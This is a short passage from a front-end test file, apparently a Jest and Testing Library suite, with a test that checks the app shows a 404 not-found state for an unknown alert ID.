      restore();
    }
  });

  it('shows a not-found state for an unknown alert', async () => {
    renderApp({ path: '/alerts/01930f6e-8a4b-7c2d-9e1f-0a1b2c3d4e5f', language: 'en' });
    expect(await screen.findByRole('alert')).toHaveTextContent('404');
  });
});
